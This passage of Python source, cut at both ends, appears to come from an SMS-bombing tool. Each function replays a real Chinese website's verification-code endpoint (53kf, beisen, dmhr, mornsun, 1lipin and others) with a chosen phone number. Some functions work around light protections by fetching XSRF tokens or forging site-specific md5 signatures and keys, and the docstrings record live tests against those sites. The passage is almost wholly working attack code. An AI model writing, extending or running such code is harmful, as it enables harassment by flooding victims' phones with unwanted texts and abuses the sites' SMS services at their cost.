        except Exception as e:
            logger.info(f'oqishang dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'oqishang失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----oqishang{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'oqishang：发送失败 {str(j)[:120]}')
    return None


def kailuo(tab, browser, phone, dry_run=True):
    """楷络实验室（183.62.135.193:806）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST。
    """
    import json as _json

    import requests

    headers = {"user-agent": "Dart/3.8 (dart:io)", "content-type": "application/json; charset=UTF-8", "accept-encoding": "gzip", "host": "183.62.135.193:806"}
    url = 'http://183.62.135.193:806/api/cynouser/send'
    payload = _json.loads("{\"phone\": \"19900000000\", \"scene\": \"register\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://183.62.135.193:806/', timeout=(8, 20), verify=False)
            logger.info(f'楷络实验室 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'楷络实验室 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'楷络实验室失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----楷络实验室{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '2102'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'楷络实验室：发送失败 {str(j)[:120]}')
    return None


def blackview4g(tab, browser, phone, dry_run=True):
    """黑view（community.blackview4g.com）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "okhttp/3.14.9", "Connection": "close", "Accept-Encoding": "gzip", "App-Key": "LingduCarLife", "webp": "true"}
    url = 'http://community.blackview4g.com/community/api/verification-code/sms'
    payload = None
    qparams = _json.loads("{\"\": \"\", \"phone\": \"19900000000\"}".replace("19900000000", phone))

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://community.blackview4g.com/', timeout=(8, 20), verify=False)
            logger.info(f'黑view dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'黑view dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'黑view失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----黑view{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'黑view：发送失败 {str(j)[:120]}')
    return None


def gxeszx(tab, browser, phone, dry_run=True):
    """广西ESZX（client.gxeszx.com）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP GET。
    """
    import json as _json

    import requests

    headers = {"Host": "client.gxeszx.com", "Connection": "keep-alive", "orderSource": "3", "content-type": "application/json", "Accept-Encoding": "gzip,compress,br,deflate", "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 MicroMessenger/8.0.48(0x18003030) NetType/WIFI Language/zh_CN", "Referer": "https://servicewechat.com/wxd051b0ba558c8459/95/page-frame.html"}
    url = 'https://client.gxeszx.com/sms/sendAuthCode.do?accountId=5000&phone=19900000000'.replace("19900000000", phone)
    payload = None
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://client.gxeszx.com/', timeout=(8, 20), verify=False)
            logger.info(f'广西ESZX dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'广西ESZX dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('GET', url, params=qparams, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'广西ESZX失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----广西ESZX{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('ret')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'广西ESZX：发送失败 {str(j)[:120]}')
    return None


def dmhr(tab, browser, phone, dry_run=True):
    """大麦HR（www.dmhr.com）短信接口（2026-12-26 实测）

    方向2 B线：从该站注册页 JS 拿到的真实请求模板（$.post('/hr/account/sendcode', {"Phone": phone, "Type": "hrRegister"})）。
    本地双测：随机号 → {"code":0,"msg":null,"data":null}；12345 → {"Code":-1,"Msg":"手机号格式不正确"}。
    """
    import requests

    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
               "X-Requested-With": "XMLHttpRequest", "Referer": "http://www.dmhr.com/",
               "Content-Type": "application/x-www-form-urlencoded"}
    url = "http://www.dmhr.com/hr/account/sendcode"
    payload = {"Phone": phone, "Type": "hrRegister"}

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('http://www.dmhr.com/', timeout=(8, 20), verify=False)
            logger.info(f'大麦HR dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'大麦HR dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, data=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'大麦HR失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----大麦HR{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'大麦HR：发送失败 {str(j)[:120]}')
    return None


def kf53(tab, browser, phone, dry_run=True):
    """53kf（www.53kf.com）注册短信接口（2026-12-27 实测）

    方向2 B线：该站注册页 JS 的真实模板 —— POST /reg/yz_phone_number
    (phonenumber, Gj_code='+86')。Laravel 站点要求先 GET 首页拿 XSRF-TOKEN
    cookie，再把 URL 解码后的值放进 X-XSRF-TOKEN 头。
    本地双测：随机号 → {"status":2,"msg":"验证码发送成功"}；12345 → {"status":0,"msg":"请检查您的手机号格式"}。
    """
    from urllib.parse import unquote

    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    base = "https://www.53kf.com/"
    sess = requests.Session()
    sess.trust_env = False
    h1 = {"User-Agent": ua}

    if dry_run:
        try:
            r = sess.get(base, headers=h1, timeout=(8, 20), verify=False)
            logger.info(f'53kf dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'53kf dry-run 异常 {type(e).__name__}')
        return None

    try:
        sess.get(base, headers=h1, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'53kf失败：首页异常 {type(e).__name__}: {e}')
        return None
    xs = sess.cookies.get('XSRF-TOKEN') or ''
    h2 = {"User-Agent": ua, "X-XSRF-TOKEN": unquote(xs),
          "X-Requested-With": "XMLHttpRequest",
          "Referer": "https://www.53kf.com/reg/index",
          "Content-Type": "application/x-www-form-urlencoded"}
    try:
        r = sess.post("https://www.53kf.com/reg/yz_phone_number",
                      data={"phonenumber": phone, "Gj_code": "+86"},
                      headers=h2, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'53kf失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----53kf{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('status')) == '2'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'53kf：发送失败 {str(j)[:120]}')
    return None


def beisen(tab, browser, phone, dry_run=True):
    """北森 beisen（www.beisen.com）登录短信接口（2026-12-27 实测）

    方向2 B线：该站移动端登录页 JS 的真实模板 —— POST /mobile/login/sendsmsform
    data {phone, new_encrypt=md5('beisen'+phone+time).substr(0,30), time=秒级时间戳}。
    本地双测：随机号 → {"status":1,"info":"发送成功"}；12345 → {"status":0,"info":"发送失败","errorMsg":"ILLEGAL_MOBILE_ERROR"}。
    """
    import hashlib
    import time

    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.beisen.com/mobile/login/sendsmsform"
    headers = {"User-Agent": ua, "X-Requested-With": "XMLHttpRequest",
               "Referer": "https://www.beisen.com/mobile/login",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.beisen.com/', timeout=(8, 20), verify=False)
            logger.info(f'北森 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'北森 dry-run 异常 {type(e).__name__}')
        return None

    ts = str(int(time.time()))
    enc = hashlib.md5(('beisen' + phone + ts).encode()).hexdigest()[:30]
    try:
        r = sess.post(url, data={"phone": phone, "new_encrypt": enc, "time": ts},
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'北森失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----北森{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('status')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'北森：发送失败 {str(j)[:120]}')
    return None


def etavisa(tab, browser, phone, dry_run=True):
    """etavisa（www.etavisa.cn）登录短信接口（2026-12-27 实测）

    方向2 B线：该站登录页 JS 的真实模板 —— POST /api/sms/send
    JSON {"mobile": phone, "event": "login"}。
    本地双测：随机号 → {"code":1,"msg":"发送成功"}；12345 → {"code":0,"msg":"手机号不正确"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.etavisa.cn/api/sms/send"
    headers = {"User-Agent": ua, "Content-Type": "application/json",
               "Referer": "https://www.etavisa.cn/", "Origin": "https://www.etavisa.cn"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.etavisa.cn/', timeout=(8, 20), verify=False)
            logger.info(f'etavisa dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'etavisa dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={"mobile": phone, "event": "login"},
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'etavisa失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----etavisa{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'etavisa：发送失败 {str(j)[:120]}')
    return None


def japma(tab, browser, phone, dry_run=True):
    """japma（www.japma.cn）登录短信接口（2026-12-27 实测）

    方向2 B线：该站登录页 JS 的真实模板 —— POST /wgxhSendCode
    form {phone}。本地双测：随机号 → {"msg":"成功","code":1,"data":1}；
    12345 → {"msg":"手机号码格式错误","code":0}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.japma.cn/wgxhSendCode"
    headers = {"User-Agent": ua, "X-Requested-With": "XMLHttpRequest",
               "Referer": "https://www.japma.cn/",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.japma.cn/', timeout=(8, 20), verify=False)
            logger.info(f'japma dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'japma dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"phone": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'japma失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----japma{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'japma：发送失败 {str(j)[:120]}')
    return None


def xjy(tab, browser, phone, dry_run=True):
    """xjy（open.xjy.cn）短信接口（2026-12-27 实测）

    方向2 B线：www.xjy.cn 前端 JS 的真实模板 —— POST https://open.xjy.cn/api/cms/send_sms
    form {mobile}。本地双测：随机号 → {"error":0,"sms_id":"..."}；
    12345 → {"error":1,"msg":"发送失败，请稍后再试"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://open.xjy.cn/api/cms/send_sms"
    headers = {"User-Agent": ua, "Referer": "https://www.xjy.cn/",
               "Origin": "https://www.xjy.cn",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.xjy.cn/', timeout=(8, 20), verify=False)
            logger.info(f'xjy dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'xjy dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"mobile": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'xjy失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----xjy{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('error')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'xjy：发送失败 {str(j)[:120]}')
    return None


def fy10(tab, browser, phone, dry_run=True):
    """10fyun（www.10fyun.com）短信接口（2026-12-27 实测）

    方向2 B线：该站注册页 JS 的真实模板 —— $.ajax('/api/sms/send', {data:{mobile}})
    （jQuery 默认 GET）。本地双测：随机号 → {"code":1,"msg":"发送成功"}；
    12345 → {"code":0,"msg":"手机号不正确"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.10fyun.com/api/sms/send"
    headers = {"User-Agent": ua, "Referer": "https://www.10fyun.com/",
               "X-Requested-With": "XMLHttpRequest"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.10fyun.com/', timeout=(8, 20), verify=False)
            logger.info(f'10fyun dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'10fyun dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={"mobile": phone}, headers=headers,
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'10fyun失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----10fyun{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'10fyun：发送失败 {str(j)[:120]}')
    return None


def dingj(tab, browser, phone, dry_run=True):
    """dingj（www.dingj.net）注册短信接口（2026-12-27 实测）

    方向2 B线：该站注册页 JS 的真实模板 —— POST /store/register/verify_code
    form {phone}。Laravel 站点：先 GET 首页拿 XSRF-TOKEN cookie，URL 解码后放
    X-XSRF-TOKEN 头（同 53kf）。
    本地双测：随机号 → {"status":1,"msg":"短信发送成功！"}；12345 → {"status":0,"msg":"手机号码 格式不正确。"}。
    """
    from urllib.parse import unquote

    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    base = "https://www.dingj.net/"
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get(base, headers={"User-Agent": ua}, timeout=(8, 20), verify=False)
            logger.info(f'dingj dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'dingj dry-run 异常 {type(e).__name__}')
        return None

    try:
        sess.get(base, headers={"User-Agent": ua}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'dingj失败：首页异常 {type(e).__name__}: {e}')
        return None
    xs = sess.cookies.get('XSRF-TOKEN') or ''
    headers = {"User-Agent": ua, "X-XSRF-TOKEN": unquote(xs),
               "X-Requested-With": "XMLHttpRequest",
               "Referer": "https://www.dingj.net/",
               "Accept": "application/json",
               "Content-Type": "application/x-www-form-urlencoded"}
    try:
        r = sess.post("https://www.dingj.net/store/register/verify_code",
                      data={"phone": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'dingj失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----dingj{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('status')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'dingj：发送失败 {str(j)[:120]}')
    return None


def huaguard(tab, browser, phone, dry_run=True):
    """hua-guard（www.hua-guard.com）短信接口（2026-12-27 实测）

    方向2 B线：该站 JS 的真实模板 —— POST /customerAccount/smsCode
    form {mobile}。本地双测：随机号 → {"result":true,"code":0}；
    12345 → {"result":false,"errorMsg":"手机号码错误"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.hua-guard.com/customerAccount/smsCode"
    headers = {"User-Agent": ua, "Referer": "https://www.hua-guard.com/",
               "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.hua-guard.com/', timeout=(8, 20), verify=False)
            logger.info(f'hua-guard dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'hua-guard dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"mobile": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'hua-guard失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----hua-guard{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('result') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'hua-guard：发送失败 {str(j)[:120]}')
    return None


def fire114(tab, browser, phone, dry_run=True):
    """fire114（www.fire114.cn）短信接口（2026-12-27 实测）

    方向2 B线：该站注册页 JS 的真实模板 —— POST /index/users/sendcode
    form {m: 手机号, p: '42669a10ca2b1a9197b044f2bd8b1c95'（页面内静态值）}。
    本地双测：随机号 → "发送成功"；12345 → "只支持11位手机号"。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.fire114.cn/index/users/sendcode"
    headers = {"User-Agent": ua, "Referer": "https://www.fire114.cn/",
               "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.fire114.cn/', timeout=(8, 20), verify=False)
            logger.info(f'fire114 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'fire114 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"m": phone, "p": "42669a10ca2b1a9197b044f2bd8b1c95"},
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'fire114失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----fire114{mask_phone(phone)}----：{text[:160]}')
    try:
        ok = '发送成功' in text
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'fire114：发送失败 {text[:120]}')
    return None


def fmill(tab, browser, phone, dry_run=True):
    """fmill（www.fmill.cn）短信接口（2026-12-27 实测）

    方向2 B线：该站 JS 的真实模板 —— GET /api/user/sendVerify?phone=
    （页面里 var urlPrefix = "/api"）。本地双测：随机号 → {"statusCode":200,"statusMsg":"操作成功","succeed":true}；
    12345 → {"statusCode":500,"statusMsg":"非法的手机号码！"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.fmill.cn/api/user/sendVerify"
    headers = {"User-Agent": ua, "Referer": "https://www.fmill.cn/",
               "X-Requested-With": "XMLHttpRequest"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.fmill.cn/', timeout=(8, 20), verify=False)
            logger.info(f'fmill dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'fmill dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={"phone": phone}, headers=headers,
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'fmill失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----fmill{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('succeed') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'fmill：发送失败 {str(j)[:120]}')
    return None


def qlims(tab, browser, phone, dry_run=True):
    """qlims（www.qlims.cn）短信接口（2026-12-27 实测）

    方向2 B线：该站页面 JS 的真实模板 —— POST /userdemand/getPhoneCode.html
    form {phone}。本地双测：随机号 → {"success":true,"msg":"发送成功"}；
    12345 → {"success":false,"msg":"手机号格式不正确"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.qlims.cn/userdemand/getPhoneCode.html"
    headers = {"User-Agent": ua, "Referer": "https://www.qlims.cn/",
               "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.qlims.cn/', timeout=(8, 20), verify=False)
            logger.info(f'qlims dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'qlims dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"phone": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'qlims失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----qlims{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('success') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'qlims：发送失败 {str(j)[:120]}')
    return None


def c87(tab, browser, phone, dry_run=True):
    """87.cn 短信接口（2026-12-27 实测）

    方向2 B线：该站前端 JS 的真实模板 —— POST /api/auth/sms/request
    JSON {"phone": ...}。本地双测：随机号 → 200 {"expiresInSeconds":600,"retryAfterSeconds":60}；
    12345 → 400 {"error":"Too small: expected string to have >=7 characters"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.87.cn/api/auth/sms/request"
    headers = {"User-Agent": ua, "Content-Type": "application/json",
               "Referer": "https://www.87.cn/", "Origin": "https://www.87.cn"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.87.cn/', timeout=(8, 20), verify=False)
            logger.info(f'87.cn dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'87.cn dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={"phone": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'87.cn失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----87.cn{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = (r.status_code == 200 and isinstance(j, dict) and not j.get('error'))
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'87.cn：发送失败 {text[:120]}')
    return None


def crd(tab, browser, phone, dry_run=True):
    """crd（www.crd.cn）预约短信接口（2026-12-27 实测）

    方向2 B线：该站 JS 的真实模板 —— POST /reservation/sendPhoneCode form {phone}。
    本地双测：随机号 → {"IsSucess":true,...}；12345 → {"IsSucess":false,"Msg":"手机号输入有误!"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.crd.cn/reservation/sendPhoneCode"
    headers = {"User-Agent": ua, "Referer": "https://www.crd.cn/",
               "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.crd.cn/', timeout=(8, 20), verify=False)
            logger.info(f'crd dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'crd dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"phone": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'crd失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----crd{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('IsSucess') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'crd：发送失败 {str(j)[:120]}')
    return None


def mornsun(tab, browser, phone, dry_run=True):
    """mornsun（www.mornsun.cn）短信接口（2026-12-27 实测）

    方向2 B线：该站页面 JS 的两步模板 —— 先 GET /index/member/getsmsregkey.html
    拿 sms_regkey（同一 session 内有效），再 POST /index/member/getsmscode.html
    form {phoneNumbers, sms_regkey}。
    本地双测：随机号 → {"code":1,"msg":"验证码已发送"}；12345 → {code:0,"phoneNumbers长度不符合要求 11"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    sess = requests.Session()
    sess.trust_env = False
    h1 = {"User-Agent": ua, "Referer": "https://www.mornsun.cn/",
          "X-Requested-With": "XMLHttpRequest"}

    if dry_run:
        try:
            r = sess.get('https://www.mornsun.cn/', timeout=(8, 20), verify=False)
            logger.info(f'mornsun dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'mornsun dry-run 异常 {type(e).__name__}')
        return None

    try:
        rk = sess.get("https://www.mornsun.cn/index/member/getsmsregkey.html",
                      headers=h1, timeout=(8, 25), verify=False)
        key = rk.json().get('msg', '')
    except Exception as e:
        logger.info(f'mornsun失败：取key异常 {type(e).__name__}: {e}')
        return None
    h2 = {"User-Agent": ua, "Referer": "https://www.mornsun.cn/",
          "X-Requested-With": "XMLHttpRequest",
          "Content-Type": "application/x-www-form-urlencoded"}
    try:
        r = sess.post("https://www.mornsun.cn/index/member/getsmscode.html",
                      data={"phoneNumbers": phone, "sms_regkey": key},
                      headers=h2, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'mornsun失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----mornsun{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'mornsun：发送失败 {str(j)[:120]}')
    return None


def lipin(tab, browser, phone, dry_run=True):
    """1lipin（www.1lipin.cn）短信接口（2026-12-27 实测）

    方向2 B线：该站 common.js 的 getCode() 真模板 —— POST /send_reg_sms
    form {phone, modelid:'2', key:'', token:'', sessionId:'', sig:'', type:'register'}。
    本地双测：随机号 → {"code":1,"msg":"短信发送成功"}；12345 → {"code":0,...}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.1lipin.cn/send_reg_sms"
    headers = {"User-Agent": ua, "Referer": "https://www.1lipin.cn/",
               "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    data = {"phone": phone, "modelid": "2", "key": "", "token": "",
            "sessionId": "", "sig": "", "type": "register"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.1lipin.cn/', timeout=(8, 20), verify=False)
            logger.info(f'1lipin dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'1lipin dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data=data, headers=headers,
